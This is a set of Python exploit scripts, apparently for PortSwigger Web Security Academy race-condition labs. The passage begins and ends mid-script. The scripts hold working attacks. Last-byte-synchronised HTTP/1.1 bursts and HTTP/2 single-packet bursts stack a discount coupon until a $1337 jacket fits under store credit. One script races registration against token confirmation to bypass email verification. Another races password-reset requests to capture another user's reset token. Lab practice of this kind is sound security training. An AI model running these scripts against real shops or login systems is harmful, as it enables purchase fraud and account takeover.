        print("FATAL: login failed, check creds/URL"); sys.exit(1)
    log("Logged in.")

    # 2. Clear cart state isn't needed on a fresh instance, but add the jacket
    log("Fetching product page for csrf...")
    r = s.get(f"{LAB}/product?productId={JACKET_PRODUCT_ID}", timeout=TIMEOUT)
    csrf = get_csrf(r.text)
    r = s.post(f"{LAB}/cart", data={"csrf": csrf, "productId": str(JACKET_PRODUCT_ID), "redir": "PRODUCT", "quantity": "1"},
               timeout=TIMEOUT)
    log(f"Added jacket to cart (status {r.status_code}).")

    # 3. Get a fresh csrf token valid for /cart/coupon (cart page has its own csrf)
    r = s.get(f"{LAB}/cart", timeout=TIMEOUT)
    csrf = get_csrf(r.text)
    if not csrf:
        print("FATAL: no csrf on cart page"); sys.exit(1)
    cookie_header = "; ".join(f"{k}={v}" for k, v in s.cookies.get_dict().items())
    log(f"Cart csrf={csrf}, cookie len={len(cookie_header)}")

    # 4. Build the raw HTTP/1.1 request for POST /cart/coupon
    body = f"csrf={csrf}&coupon=PROMO20".encode()
    req_head = (
        f"POST /cart/coupon HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Cookie: {cookie_header}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
    ).encode() + body[:-1]
    tail_byte = body[-1:]   # final byte withheld until release

    # 5. Pre-open BURST_SIZE TLS sockets, send everything except the final byte
    log(f"Opening {BURST_SIZE} TLS sockets and sending head (holding back last byte)...")
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    socks = []
    for i in range(BURST_SIZE):
        try:
            raw = socket.create_connection((HOST, 443), timeout=5)
            ss = ctx.wrap_socket(raw, server_hostname=HOST)
            ss.sendall(req_head)
            socks.append(ss)
        except Exception as e:
            pass  # drop failed connections, don't let one kill the run
    log(f"{len(socks)}/{BURST_SIZE} sockets ready.")

    # 6. Single tight loop releases the final byte on every socket, back-to-back
    log("FIRING final bytes now...")
    t0 = time.perf_counter()
    for ss in socks:
        try:
            ss.sendall(tail_byte)
        except Exception:
            pass
    t1 = time.perf_counter()
    log(f"Burst fired in {(t1-t0)*1000:.2f}ms")

    # 7. Close all sockets immediately, don't wait to read responses
    for ss in socks:
        try:
            ss.close()
        except Exception:
            pass

    # 8. Check result with retry/backoff (server may be briefly loaded)
    time.sleep(1.5)
    total = None
    for attempt in range(5):
        try:
            r = s.get(f"{LAB}/cart", timeout=TIMEOUT)
            m = re.search(r'Total:\s*\$?([\d.,]+)', r.text)
            if m:
                total = m.group(1)
                break
        except Exception as e:
            log(f"cart check attempt {attempt+1} failed ({e}), backing off...")
            time.sleep(2 * (attempt + 1))

    if total is None:
        print("[-] Could not read cart total after burst. Check manually in browser.")
    else:
        log(f"Cart total after burst: ${total}")
        try:
            val = float(total.replace(",", ""))
            if val <= 50.00:
                log("UNDER STORE CREDIT — go checkout now!")
            else:
                log("Still above $50 store credit. This was the one shot — no auto-retry.")
        except ValueError:
            pass

if __name__ == "__main__":
    main()
```

===== race_register.py =====
```
import requests, re, socket, ssl, time, random, string
from h2.connection import H2Connection
from h2.config import H2Configuration
from urllib.parse import urlencode

HOST = "0ae30038047f82ef8089ee34003000db.web-security-academy.net"
BASE = f"https://{HOST}"
EXPLOIT_ID = "0ac80046041c82f0803fed9d016100ea"
PASSWORD = "Peace12345!"
N_CONFIRM_STREAMS = 150

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

def rand_user():
    return "pr" + "".join(random.choices(string.ascii_lowercase + string.digits, k=8))

def send_race(csrf, cookie_header, username, email, password, n_confirm):
    reg_body = urlencode({
        "csrf": csrf,
        "username": username,
        "email": email,
        "password": password,
    }).encode()

    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2"])
    sock = socket.create_connection((HOST, 443), timeout=15)
    tls = ctx.wrap_socket(sock, server_hostname=HOST)
    assert tls.selected_alpn_protocol() == "h2"

    conn = H2Connection(config=H2Configuration(client_side=True))
    conn.initiate_connection()
    tls.sendall(conn.data_to_send())

    streams = []

    reg_sid = conn.get_next_available_stream_id()
    reg_headers = [
        (":method", "POST"),
        (":authority", HOST),
        (":scheme", "https"),
        (":path", "/register"),
        ("cookie", cookie_header),
        ("content-type", "application/x-www-form-urlencoded"),
        ("content-length", str(len(reg_body))),
    ]
    conn.send_headers(reg_sid, reg_headers, end_stream=False)
    conn.send_data(reg_sid, reg_body[:-1], end_stream=False)
    streams.append((reg_sid, reg_body[-1:], "register"))

    confirm_sids = []
    for i in range(n_confirm):
        sid = conn.get_next_available_stream_id()
        headers = [
            (":method", "POST"),
            (":authority", HOST),
            (":scheme", "https"),
            (":path", "/confirm?token[]="),
            ("cookie", cookie_header),
            ("content-type", "application/x-www-form-urlencoded"),
            ("content-length", "0"),
        ]
        conn.send_headers(sid, headers, end_stream=False)
        confirm_sids.append(sid)

    tls.sendall(conn.data_to_send())

    conn.send_data(reg_sid, reg_body[-1:], end_stream=True)
    for sid in confirm_sids:
        conn.send_data(sid, b"", end_stream=True)
    tls.sendall(conn.data_to_send())

    responses = {}
    end_time = time.time() + 6
    while time.time() < end_time:
        tls.settimeout(1)
        try:
            data = tls.recv(65535)
        except socket.timeout:
            continue
        if not data:
            break
        events = conn.receive_data(data)
        for event in events:
            cls = type(event).__name__
            if cls == "ResponseReceived":
                sid = event.stream_id
                status = None
                for k, v in event.headers:
                    if k in (b":status", ":status"):
                        status = v
                responses[sid] = [status, b""]
            elif cls == "DataReceived":
                sid = event.stream_id
                if sid in responses:
                    responses[sid][1] += event.data
                conn.acknowledge_received_data(len(event.data), sid)
        out = conn.data_to_send()
        if out:
            tls.sendall(out)
    tls.close()
    return reg_sid, confirm_sids, responses

def run_attempt():
    s = requests.Session()
    r = s.get(f"{BASE}/register", timeout=15)
    csrf = get_csrf(r.text)
    cookies = s.cookies.get_dict()
    cookie_header = "; ".join(f"{k}={v}" for k, v in cookies.items())

    username = rand_user()
    email = f"{username}@ginandjuice.shop"

    reg_sid, confirm_sids, responses = send_race(csrf, cookie_header, username, email, PASSWORD, N_CONFIRM_STREAMS)

    reg_status = responses.get(reg_sid, [None, b""])[0]
    wins = []
    for sid in confirm_sids:
        status, body = responses.get(sid, [None, b""])
        if status == b"200" or status == "200":
            wins.append((sid, body))
    return username, reg_status, wins

MAX_TRIES = 25
for attempt in range(1, MAX_TRIES + 1):
    username, reg_status, wins = run_attempt()
    print(f"attempt {attempt}: username={username} reg_status={reg_status} wins={len(wins)}")
    if wins:
        print("\n*** WIN ***")
        print("username:", username)
        for sid, body in wins[:3]:
            print("win body:", body[:200])
        print("password:", PASSWORD)
        break
else:
    print("No win after", MAX_TRIES, "attempts")
```

===== race_reset.py =====
```
import requests, re, socket, ssl, time
from h2.connection import H2Connection
from h2.config import H2Configuration
from urllib.parse import urlencode

HOST = "0a71007b0376858480b2f8b7009a00cb.web-security-academy.net"
BASE = f"https://{HOST}"
EXPLOIT_ID = "0aa800a30370853880caf70501aa0096"
EMAIL_API = f"https://exploit-{EXPLOIT_ID}.exploit-server.net"

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

def new_session():
    s = requests.Session()
    r = s.get(f"{BASE}/forgot-password", timeout=15)
    csrf = get_csrf(r.text)
    cookies = s.cookies.get_dict()
    cookie_header = "; ".join(f"{k}={v}" for k, v in cookies.items())
    return csrf, cookie_header

def build_body(username, csrf):
    return urlencode({"csrf": csrf, "username": username}).encode()

def send_race(csrf1, cookie1, user1, csrf2, cookie2, user2):
    body1 = build_body(user1, csrf1)
    body2 = build_body(user2, csrf2)

    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2"])
    sock = socket.create_connection((HOST, 443), timeout=15)
    tls = ctx.wrap_socket(sock, server_hostname=HOST)
    assert tls.selected_alpn_protocol() == "h2"

    conn = H2Connection(config=H2Configuration(client_side=True))
    conn.initiate_connection()
    tls.sendall(conn.data_to_send())

    streams = []
    for body, cookie_header in ((body1, cookie1), (body2, cookie2)):
        sid = conn.get_next_available_stream_id()
        headers = [
            (":method", "POST"),
            (":authority", HOST),
            (":scheme", "https"),
            (":path", "/forgot-password"),
            ("cookie", cookie_header),
            ("content-type", "application/x-www-form-urlencoded"),
            ("content-length", str(len(body))),
        ]
        conn.send_headers(sid, headers, end_stream=False)
        conn.send_data(sid, body[:-1], end_stream=False)
        streams.append((sid, body[-1:]))

    tls.sendall(conn.data_to_send())
    for sid, last_byte in streams:
        conn.send_data(sid, last_byte, end_stream=True)
    tls.sendall(conn.data_to_send())

    end_time = time.time() + 3
    while time.time() < end_time:
        tls.settimeout(1)
        try:
            data = tls.recv(65535)
        except socket.timeout:
            continue
        if not data:
            break
        conn.receive_data(data)
        out = conn.data_to_send()
        if out:
            tls.sendall(out)
    tls.close()

def get_latest_token():
    r = requests.get(f"{EMAIL_API}/email", timeout=15)
    html = r.text
    rows = re.findall(r'<tr>(.*?)</tr>', html, re.DOTALL)
    for row in rows[1:]:
        m = re.search(r'token=([0-9a-f]{40})', row)
        sent_m = re.search(r'<td>([\d\- :+]+)</td>', row)
        if m:
            return m.group(1), sent_m.group(1) if sent_m else None
    return None, None

MAX_TRIES = 15
seen_tokens_before = set()

# record any token already in inbox before we start, so we don't act on stale ones
r = requests.get(f"{EMAIL_API}/email", timeout=15)
seen_tokens_before = set(re.findall(r'token=([0-9a-f]{40})', r.text))
print("tokens already in inbox before attack:", seen_tokens_before)

for attempt in range(1, MAX_TRIES + 1):
    csrf1, cookie1 = new_session()
    csrf2, cookie2 = new_session()

    send_race(csrf1, cookie1, "wiener", csrf2, cookie2, "carlos")
    time.sleep(1.5)

    r = requests.get(f"{EMAIL_API}/email", timeout=15)
    tokens_now = re.findall(r'token=([0-9a-f]{40})', r.text)
    new_tokens = [t for t in tokens_now if t not in seen_tokens_before]

    print(f"attempt {attempt}: new tokens this round: {new_tokens}")

    if len(new_tokens) == 1:
        print(f"\n*** POSSIBLE WIN on attempt {attempt} - only ONE new confirmation email arrived ***")
        print("Token:", new_tokens[0])
        print(f"Try: {BASE}/forgot-password?user=carlos&token={new_tokens[0]}")
        break

    seen_tokens_before = set(tokens_now)
else:
    print("No single-email win after", MAX_TRIES, "attempts - rerun the loop again")
```

===== race_robust.py =====
```
import socket
import ssl
import re
import math
import time
import requests
from urllib.parse import urlparse

LAB = "https://0a260074045b554d80b1e9d800d700d0.web-security-academy.net"
CREDS = {"username": "wiener", "password": "peter"}
JACKET_PRODUCT_ID = "1"
CREDIT = 50.00
JACKET_PRICE = 1337.00
BURST_SIZE = 50
MAX_ATTEMPTS = 10
HTTP_TIMEOUT = 15
COOLDOWN_SECONDS = 3

parsed = urlparse(LAB)
HOST = parsed.hostname
PORT = 443

CSRF_RE = re.compile(r'name="csrf" value="([^"]+)"')
PRICE_RE = re.compile(r'\$([0-9]+\.[0-9]{2})')


def with_retry(fn, *args, retries=4, label="request", **kwargs):
    last_exc = None
    for attempt in range(1, retries + 1):
        try:
            return fn(*args, **kwargs)
        except Exception as e:
            last_exc = e
            wait = 2 * attempt
            print(f"[!] {label} failed ({e}), retrying in {wait}s... ({attempt}/{retries})")
            time.sleep(wait)
    raise last_exc


def get_csrf(session, path):
    r = with_retry(session.get, f"{LAB}{path}", timeout=HTTP_TIMEOUT, label=f"GET {path}")
    m = CSRF_RE.search(r.text)
    return (m.group(1) if m else None), r.text


def login(session):
    csrf, _ = get_csrf(session, "/login")
    with_retry(session.post, f"{LAB}/login", data={
        "csrf": csrf, "username": CREDS["username"], "password": CREDS["password"]
    }, timeout=HTTP_TIMEOUT, label="login POST")


def add_to_cart(session):
    csrf, _ = get_csrf(session, f"/product?productId={JACKET_PRODUCT_ID}")
    with_retry(session.post, f"{LAB}/cart", data={
        "csrf": csrf, "productId": JACKET_PRODUCT_ID, "redir": "PRODUCT", "quantity": "1"
    }, timeout=HTTP_TIMEOUT, label="add-to-cart POST")


def get_cart_total(session):
    r = with_retry(session.get, f"{LAB}/cart", timeout=HTTP_TIMEOUT, label="GET /cart")
    prices = PRICE_RE.findall(r.text)
    return r.text, (float(prices[-1]) if prices else None)


def remove_coupon(session):
    csrf, _ = get_csrf(session, "/cart")
    with_retry(session.post, f"{LAB}/cart/coupon/remove", data={
        "csrf": csrf, "coupon": "PROMO20"
    }, timeout=HTTP_TIMEOUT, label="remove-coupon POST")


def checkout(session):
    csrf, _ = get_csrf(session, "/cart")
    r = with_retry(session.post, f"{LAB}/cart/checkout", data={"csrf": csrf}, timeout=HTTP_TIMEOUT, label="checkout POST")
    return r.status_code, r.text


def cookie_header(session):
    jar = session.cookies.get_dict()
    return "; ".join(f"{k}={v}" for k, v in jar.items())


def build_request_bytes(csrf, cookies):
    body = f"csrf={csrf}&coupon=PROMO20"
    req = (
        f"POST /cart/coupon HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Cookie: {cookies}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
        f"{body}"
    ).encode()
    return req[:-1], req[-1:]


def open_connection():
    ctx = ssl.create_default_context()
    raw = socket.create_connection((HOST, PORT), timeout=8)
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    sock = ctx.wrap_socket(raw, server_hostname=HOST)
    return sock


def tight_loop_burst(csrf, cookies, n):
    head, tail = build_request_bytes(csrf, cookies)

    socks = []
    for i in range(n):
        try:
            s = open_connection()
            s.sendall(head)
            socks.append(s)
        except Exception:
            pass
    print(f"[*]     {len(socks)}/{n} connections ready. Firing tight-loop burst now...")

    t0 = time.perf_counter()
    for s in socks:
        try:
            s.sendall(tail)
        except Exception:
            pass
    t1 = time.perf_counter()
    print(f"[*]     burst fired in {(t1 - t0) * 1000:.2f}ms across {len(socks)} connections")

    # close immediately - we don't need the responses, just free the server-side resources fast
    for s in socks:
        try:
            s.close()
        except Exception:
            pass


def main():
    session = requests.Session()
    print("[*] Logging in and adding jacket to cart...")
    login(session)
    add_to_cart(session)

    for attempt in range(1, MAX_ATTEMPTS + 1):
        _, total = get_cart_total(session)
        print(f"[*] Attempt {attempt}: cart total before burst: ${total:.2f}")

        if total <= CREDIT:
            print(f"[+] Total ${total:.2f} already within credit! Checking out...")
            status, body = checkout(session)
            print(f"[*] Checkout status: {status}")
            if "congratulations" in body.lower() or "solved" in body.lower():
                print("[+] LAB SOLVED")
            return

        csrf, _ = get_csrf(session, "/cart")
        cookies = cookie_header(session)
        tight_loop_burst(csrf, cookies, BURST_SIZE)

        print(f"[*]     cooling down {COOLDOWN_SECONDS}s before checking result...")
        time.sleep(COOLDOWN_SECONDS)

        _, new_total = get_cart_total(session)
        if new_total is None:
            print("[!] Could not read cart total after burst, skipping")
            continue

        ratio = new_total / total if new_total < total else 1
        stacks = round(math.log(ratio, 0.8)) if ratio < 1 else 0
        print(f"[*] Attempt {attempt}: ${total:.2f} -> ${new_total:.2f}  (~{stacks} stack(s))")

        if new_total <= CREDIT:
            print(f"[+] Total ${new_total:.2f} within credit ${CREDIT:.2f}! Checking out...")
            status, body = checkout(session)
            print(f"[*] Checkout status: {status}")
            if "congratulations" in body.lower() or "solved" in body.lower():
                print("[+] LAB SOLVED")
            else:
                print("[*] Checkout response snippet:", body[:400])
            return

        print(f"[*] Not enough yet. Removing coupon and retrying after cooldown...")
        remove_coupon(session)
        print(f"[*]     cooling down {COOLDOWN_SECONDS}s before next burst...")
        time.sleep(COOLDOWN_SECONDS)

    print(f"[!] Gave up after {MAX_ATTEMPTS} attempts.")


if __name__ == "__main__":
    main()
```

===== race_singlepacket.py =====
```
import socket
import ssl
import threading
import re
import math
import time
import requests
from urllib.parse import urlparse

LAB = "https://0a260074045b554d80b1e9d800d700d0.web-security-academy.net"
CREDS = {"username": "wiener", "password": "peter"}
JACKET_PRODUCT_ID = "1"
JACKET_PRICE = 1337.00
CREDIT = 45.77
BURST_SIZE = 40
MAX_ROUNDS = 15
HTTP_TIMEOUT = 10
READY_WAIT_MAX = 6  # seconds to wait for threads to be ready before firing anyway

parsed = urlparse(LAB)
HOST = parsed.hostname
PORT = 443

CSRF_RE = re.compile(r'name="csrf" value="([^"]+)"')
PRICE_RE = re.compile(r'\$([0-9]+\.[0-9]{2})')


def get_csrf(session, path):
    r = session.get(f"{LAB}{path}", timeout=HTTP_TIMEOUT)
    m = CSRF_RE.search(r.text)
    return (m.group(1) if m else None), r.text


def login(session):
    csrf, _ = get_csrf(session, "/login")
    session.post(f"{LAB}/login", data={
        "csrf": csrf, "username": CREDS["username"], "password": CREDS["password"]
    }, timeout=HTTP_TIMEOUT)


def add_to_cart(session):
    csrf, _ = get_csrf(session, f"/product?productId={JACKET_PRODUCT_ID}")
    session.post(f"{LAB}/cart", data={
        "csrf": csrf, "productId": JACKET_PRODUCT_ID, "redir": "PRODUCT", "quantity": "1"
    }, timeout=HTTP_TIMEOUT)


def get_cart_total(session):
    r = session.get(f"{LAB}/cart", timeout=HTTP_TIMEOUT)
    prices = PRICE_RE.findall(r.text)
    return r.text, (float(prices[-1]) if prices else None)


def checkout(session):
    csrf, _ = get_csrf(session, "/cart")
    r = session.post(f"{LAB}/cart/checkout", data={"csrf": csrf}, timeout=HTTP_TIMEOUT)
    return r.status_code, r.text


def cookie_header(session):
    jar = session.cookies.get_dict()
    return "; ".join(f"{k}={v}" for k, v in jar.items())


def build_request_bytes(csrf, cookies):
    body = f"csrf={csrf}&coupon=PROMO20"
    req = (
        f"POST /cart/coupon HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Cookie: {cookies}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
        f"{body}"
    ).encode()
    return req[:-1], req[-1:]


ready_lock = threading.Lock()
ready_count = [0]


def worker(idx, head, tail, release_event, results):
    sock = None
    try:
        ctx = ssl.create_default_context()
        raw = socket.create_connection((HOST, PORT), timeout=8)
        raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        sock = ctx.wrap_socket(raw, server_hostname=HOST)
        sock.sendall(head)

        with ready_lock:
            ready_count[0] += 1

        # wait for the main thread's release signal (not a strict barrier)
        released = release_event.wait(timeout=READY_WAIT_MAX + 5)
        if not released:
            results[idx] = b"NEVER_RELEASED"
            return

        sock.sendall(tail)

        sock.settimeout(8)
        resp = b""
        try:
            while True:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                resp += chunk
                if len(resp) > 2000:
                    break
        except socket.timeout:
            pass
        results[idx] = resp
    except Exception as e:
        results[idx] = ("CONNECT_FAIL:" + str(e)).encode()
    finally:
        if sock:
            try:
                sock.close()
            except Exception:
                pass


def single_packet_burst(csrf, cookies, n):
    release_event = threading.Event()
    results = [None] * n
    ready_count[0] = 0
    threads = []
    for i in range(n):
        head, tail = build_request_bytes(csrf, cookies)
        t = threading.Thread(target=worker, args=(i, head, tail, release_event, results))
        t.start()
        threads.append(t)

    # wait until everyone (or most) are ready, up to READY_WAIT_MAX seconds, then fire regardless
    deadline = time.time() + READY_WAIT_MAX
    while time.time() < deadline:
        with ready_lock:
            if ready_count[0] >= n:
                break
        time.sleep(0.05)

    with ready_lock:
        ready_now = ready_count[0]
    release_event.set()  # fire whoever is ready right now, no matter what

    for t in threads:
        t.join(timeout=15)

    failed = sum(1 for r in results if r is not None and (r.startswith(b"CONNECT_FAIL") or r == b"NEVER_RELEASED"))
    print(f"[*]   burst: {ready_now}/{n} connections ready before release, {failed} failed/timed out")
    return results


def attempt_round(round_num):
    print(f"[*] Round {round_num}: starting fresh session...")
    session = requests.Session()

    try:
        login(session)
        add_to_cart(session)
    except Exception as e:
        print(f"[!] Round {round_num}: setup failed ({e}), skipping")
        return None, False

    try:
        _, before = get_cart_total(session)
        csrf, _ = get_csrf(session, "/cart")
    except Exception as e:
        print(f"[!] Round {round_num}: pre-burst fetch failed ({e})")
        return None, False

    cookies = cookie_header(session)

    single_packet_burst(csrf, cookies, BURST_SIZE)

    try:
        _, after = get_cart_total(session)
    except Exception as e:
        print(f"[!] Round {round_num}: post-burst cart check failed ({e})")
        return None, False

    if before is None or after is None or after >= before:
        print(f"[*] Round {round_num}: no discount landed (total stayed ${after})")
        return after, False

    ratio = after / before
    stacks = round(math.log(ratio, 0.8)) if ratio < 1 else 0
    print(f"[*] Round {round_num}: ${before:.2f} -> ${after:.2f}  (~{stacks} stack(s) landed)")

    if after <= CREDIT:
        print(f"[+] Total ${after:.2f} is within credit ${CREDIT}! Checking out...")
        try:
            status, body = checkout(session)
            print(f"[*] Checkout status: {status}")
            if "congratulations" in body.lower() or "solved" in body.lower():
                print("[+] LAB SOLVED")
            else:
                print("[*] Checkout response snippet:", body[:400])
        except Exception as e:
            print(f"[!] Checkout request failed: {e}")
        return after, True
    return after, False


def main():
    best = JACKET_PRICE
    for round_num in range(1, MAX_ROUNDS + 1):
        after, solved = attempt_round(round_num)
        if solved:
            return
        if after is not None and after < best:
            best = after
    print(f"[!] Gave up after {MAX_ROUNDS} rounds. Best total seen: ${best:.2f} (need <= ${CREDIT}).")


if __name__ == "__main__":
    main()
```

===== race_tightloop.py =====
```
import socket
import ssl
import selectors
import re
import math
import time
import requests
from urllib.parse import urlparse

LAB = "https://0a260074045b554d80b1e9d800d700d0.web-security-academy.net"
CREDS = {"username": "wiener", "password": "peter"}
JACKET_PRODUCT_ID = "1"
CREDIT = 50.00
JACKET_PRICE = 1337.00
BURST_SIZE = 60
MAX_ATTEMPTS = 6
HTTP_TIMEOUT = 10

parsed = urlparse(LAB)
HOST = parsed.hostname
PORT = 443

CSRF_RE = re.compile(r'name="csrf" value="([^"]+)"')
PRICE_RE = re.compile(r'\$([0-9]+\.[0-9]{2})')


def get_csrf(session, path):
    r = session.get(f"{LAB}{path}", timeout=HTTP_TIMEOUT)
    m = CSRF_RE.search(r.text)
    return (m.group(1) if m else None), r.text


def login(session):
    csrf, _ = get_csrf(session, "/login")
    session.post(f"{LAB}/login", data={
        "csrf": csrf, "username": CREDS["username"], "password": CREDS["password"]
    }, timeout=HTTP_TIMEOUT)


def add_to_cart(session):
    csrf, _ = get_csrf(session, f"/product?productId={JACKET_PRODUCT_ID}")
    session.post(f"{LAB}/cart", data={
        "csrf": csrf, "productId": JACKET_PRODUCT_ID, "redir": "PRODUCT", "quantity": "1"
    }, timeout=HTTP_TIMEOUT)


def get_cart_total(session):
    r = session.get(f"{LAB}/cart", timeout=HTTP_TIMEOUT)
    prices = PRICE_RE.findall(r.text)
    return r.text, (float(prices[-1]) if prices else None)


def remove_coupon(session):
    csrf, _ = get_csrf(session, "/cart")
    session.post(f"{LAB}/cart/coupon/remove", data={
        "csrf": csrf, "coupon": "PROMO20"
    }, timeout=HTTP_TIMEOUT)


def checkout(session):
    csrf, _ = get_csrf(session, "/cart")
    r = session.post(f"{LAB}/cart/checkout", data={"csrf": csrf}, timeout=HTTP_TIMEOUT)
    return r.status_code, r.text


def cookie_header(session):
    jar = session.cookies.get_dict()
    return "; ".join(f"{k}={v}" for k, v in jar.items())


def build_request_bytes(csrf, cookies):
    body = f"csrf={csrf}&coupon=PROMO20"
    req = (
        f"POST /cart/coupon HTTP/1.1\r\n"
        f"Host: {HOST}\r\n"
        f"Cookie: {cookies}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Connection: close\r\n"
        f"\r\n"
        f"{body}"
    ).encode()
    return req[:-1], req[-1:]


def open_connection():
    ctx = ssl.create_default_context()
    raw = socket.create_connection((HOST, PORT), timeout=8)
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    sock = ctx.wrap_socket(raw, server_hostname=HOST)
    return sock


def tight_loop_burst(csrf, cookies, n):
    head, tail = build_request_bytes(csrf, cookies)

    socks = []
    print(f"[*]     opening {n} connections and sending headers...")
    for i in range(n):
        try:
            s = open_connection()
            s.sendall(head)
            socks.append(s)
        except Exception:
            pass
    print(f"[*]     {len(socks)}/{n} connections ready. Firing tight-loop burst now...")

    # THE critical moment: one thread, back-to-back syscalls, nothing else in between
    t0 = time.perf_counter()
    for s in socks:
        try:
            s.sendall(tail)
        except Exception:
            pass
    t1 = time.perf_counter()
    print(f"[*]     burst fired in {(t1 - t0) * 1000:.2f}ms across {len(socks)} connections")

    # read responses via selector, non-blocking, short overall window
    sel = selectors.DefaultSelector()
    for s in socks:
        s.setblocking(False)
        try:
            sel.register(s, selectors.EVENT_READ)
        except Exception:
            pass

    deadline = time.time() + 6
    while time.time() < deadline:
        events = sel.select(timeout=0.5)
        if not events:
            continue
        for key, _ in events:
            try:
                key.fileobj.recv(4096)
            except Exception:
                pass

    for s in socks:
        try:
            sel.unregister(s)
        except Exception:
            pass
        try:
            s.close()
        except Exception:
            pass


def main():
    session = requests.Session()
    print("[*] Logging in and adding jacket to cart...")
    login(session)
    add_to_cart(session)

    for attempt in range(1, MAX_ATTEMPTS + 1):
        _, total = get_cart_total(session)
        print(f"[*] Attempt {attempt}: cart total before burst: ${total:.2f}")

        if total <= CREDIT:
            print(f"[+] Total ${total:.2f} already within credit! Checking out...")
            status, body = checkout(session)
            print(f"[*] Checkout status: {status}")
            if "congratulations" in body.lower() or "solved" in body.lower():
                print("[+] LAB SOLVED")
            return

        csrf, _ = get_csrf(session, "/cart")
        cookies = cookie_header(session)
        tight_loop_burst(csrf, cookies, BURST_SIZE)

        _, new_total = get_cart_total(session)
        if new_total is None:
            print("[!] Could not read cart total after burst")
            continue

        ratio = new_total / total if new_total < total else 1
        stacks = round(math.log(ratio, 0.8)) if ratio < 1 else 0
        print(f"[*] Attempt {attempt}: ${total:.2f} -> ${new_total:.2f}  (~{stacks} stack(s))")

        if new_total <= CREDIT:
            print(f"[+] Total ${new_total:.2f} within credit ${CREDIT:.2f}! Checking out...")
            status, body = checkout(session)
            print(f"[*] Checkout status: {status}")
            if "congratulations" in body.lower() or "solved" in body.lower():
                print("[+] LAB SOLVED")
            else:
                print("[*] Checkout response snippet:", body[:400])
            return

        print(f"[*] Not enough yet. Removing coupon (full reset) and retrying with a bigger/fresh burst...")
        remove_coupon(session)

    print(f"[!] Gave up after {MAX_ATTEMPTS} attempts. Consider raising BURST_SIZE further.")


if __name__ == "__main__":
    main()
```

===== race_warmpool.py =====
```
import re
import math
import time
import requests
from requests.adapters import HTTPAdapter
from concurrent.futures import ThreadPoolExecutor, as_completed

LAB = "https://0a260074045b554d80b1e9d800d700d0.web-security-academy.net"
CREDS = {"username": "wiener", "password": "peter"}
JACKET_PRODUCT_ID = "1"
CREDIT = 50.00
JACKET_PRICE = 1337.00
POOL_SIZE = 30
MAX_ATTEMPTS = 10
HTTP_TIMEOUT = 15
COOLDOWN_SECONDS = 2

CSRF_RE = re.compile(r'name="csrf" value="([^"]+)"')
PRICE_RE = re.compile(r'\$([0-9]+\.[0-9]{2})')


def make_session():
    s = requests.Session()
    adapter = HTTPAdapter(pool_connections=POOL_SIZE, pool_maxsize=POOL_SIZE, max_retries=0)
    s.mount("https://", adapter)
    return s


def with_retry(fn, *args, retries=4, label="request", **kwargs):
    last_exc = None
    for attempt in range(1, retries + 1):
        try:
            return fn(*args, **kwargs)
        except Exception as e:
            last_exc = e
            wait = 2 * attempt
            print(f"[!] {label} failed ({e}), retrying in {wait}s... ({attempt}/{retries})")
            time.sleep(wait)
    raise last_exc


def get_csrf(session, path):
    r = with_retry(session.get, f"{LAB}{path}", timeout=HTTP_TIMEOUT, label=f"GET {path}")
    m = CSRF_RE.search(r.text)
    return (m.group(1) if m else None), r.text


def login(session):
    csrf, _ = get_csrf(session, "/login")
    with_retry(session.post, f"{LAB}/login", data={
        "csrf": csrf, "username": CREDS["username"], "password": CREDS["password"]
    }, timeout=HTTP_TIMEOUT, label="login POST")


def add_to_cart(session):
    csrf, _ = get_csrf(session, f"/product?productId={JACKET_PRODUCT_ID}")
    with_retry(session.post, f"{LAB}/cart", data={
        "csrf": csrf, "productId": JACKET_PRODUCT_ID, "redir": "PRODUCT", "quantity": "1"
    }, timeout=HTTP_TIMEOUT, label="add-to-cart POST")


def get_cart_total(session):
    r = with_retry(session.get, f"{LAB}/cart", timeout=HTTP_TIMEOUT, label="GET /cart")
    prices = PRICE_RE.findall(r.text)
    return r.text, (float(prices[-1]) if prices else None)


def remove_coupon(session):
    csrf, _ = get_csrf(session, "/cart")
    with_retry(session.post, f"{LAB}/cart/coupon/remove", data={
        "csrf": csrf, "coupon": "PROMO20"
    }, timeout=HTTP_TIMEOUT, label="remove-coupon POST")


def checkout(session):
    csrf, _ = get_csrf(session, "/cart")
    r = with_retry(session.post, f"{LAB}/cart/checkout", data={"csrf": csrf}, timeout=HTTP_TIMEOUT, label="checkout POST")
    return r.status_code, r.text


def warm_pool(session, n):
    def ping(_):
        try:
            session.get(f"{LAB}/cart", timeout=HTTP_TIMEOUT)
            return True
        except Exception:
            return False

    with ThreadPoolExecutor(max_workers=n) as pool:
        results = list(pool.map(ping, range(n)))
    warmed = sum(1 for r in results if r)
    print(f"[*]     warmed {warmed}/{n} connections in the pool")


def fire_burst(session, csrf, n):
    def fire(_):
        try:
            r = session.post(f"{LAB}/cart/coupon", data={"csrf": csrf, "coupon": "PROMO20"}, timeout=HTTP_TIMEOUT)
            return r.status_code
        except Exception:
            return None

    t0 = time.perf_counter()
    with ThreadPoolExecutor(max_workers=n) as pool:
        futures = [pool.submit(fire, i) for i in range(n)]
        for f in as_completed(futures):
            f.result()
    t1 = time.perf_counter()
